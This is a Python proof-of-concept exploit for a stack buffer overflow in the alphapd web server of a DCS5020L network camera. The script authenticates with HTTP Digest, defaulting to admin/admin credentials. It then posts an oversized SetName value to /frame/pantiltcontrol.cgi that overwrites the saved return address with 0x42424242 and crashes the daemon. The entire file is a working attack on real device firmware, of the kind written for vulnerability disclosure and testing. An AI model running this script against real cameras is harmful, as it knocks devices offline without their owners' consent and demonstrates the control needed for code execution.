#!/usr/bin/env python3
"""DCS5020L-F1: alphapd /frame/pantiltcontrol.cgi SetName stack buffer overflow.

Usage: python3 poc.py <host> [port] [user] [password]
Default credentials are admin/admin (factory default has no password; pass '' if needed).

Expected result: the request returns 204 and the alphapd process dies with SIGSEGV at
0x42424242 (the value written over the saved return address).
"""
import hashlib
import http.client
import re
import sys

PATH = "/frame/pantiltcontrol.cgi"
MARKER = "BBBB"


def md5(text):
    return hashlib.md5(text.encode()).hexdigest()


def build_body():
    return ("SetName=" + "A" * 100 + MARKER
            + "&PanTiltHorizontal=1&PanTiltVertical=1&SetPosition=1")


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.100"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    user = sys.argv[3] if len(sys.argv) > 3 else "admin"
    password = sys.argv[4] if len(sys.argv) > 4 else "admin"
    referer = "http://%s/pantilt.htm" % host

    conn = http.client.HTTPConnection(host, port, timeout=10)
    conn.request("GET", PATH, headers={"Referer": referer})
    resp = conn.getresponse()
    resp.read()
    challenge = resp.getheader("WWW-Authenticate") or ""
    if resp.status != 401 or "Digest" not in challenge:
        print("[!] Expected a Digest challenge, got HTTP %d" % resp.status)
        return 1

    realm = re.search(r'realm="([^"]*)"', challenge).group(1)
    nonce = re.search(r'nonce="([^"]*)"', challenge).group(1)
    qop = "auth" if 'qop="auth"' in challenge else None
    nc, cnonce = "00000001", "0a4f113b"

    ha1 = md5("%s:%s:%s" % (user, realm, password))
    ha2 = md5("POST:%s" % PATH)
    if qop:
        digest = md5("%s:%s:%s:%s:%s:%s" % (ha1, nonce, nc, cnonce, qop, ha2))
        auth = ('Digest username="%s", realm="%s", nonce="%s", uri="%s", '
                'response="%s", qop=%s, nc=%s, cnonce="%s"'
                % (user, realm, nonce, PATH, digest, qop, nc, cnonce))
    else:
        digest = md5("%s:%s:%s" % (ha1, nonce, ha2))
        auth = ('Digest username="%s", realm="%s", nonce="%s", uri="%s", response="%s"'
                % (user, realm, nonce, PATH, digest))

    body = build_body()
    headers = {
        "Referer": referer,
        "Content-Type": "application/x-www-form-urlencoded",
        "Authorization": auth,
        "Content-Length": str(len(body)),
    }
    conn = http.client.HTTPConnection(host, port, timeout=10)
    conn.request("POST", PATH, body=body, headers=headers)
    resp = conn.getresponse()
    print("[+] POST %s -> HTTP %d (body length %d)" % (PATH, resp.status, len(body)))
    print("[+] Saved $ra overwritten with 0x%s" % MARKER.encode().hex())
    print("[+] If alphapd terminated, the overflow succeeded; the fault address is 0x42424242")
    return 0


if __name__ == "__main__":
    sys.exit(main())
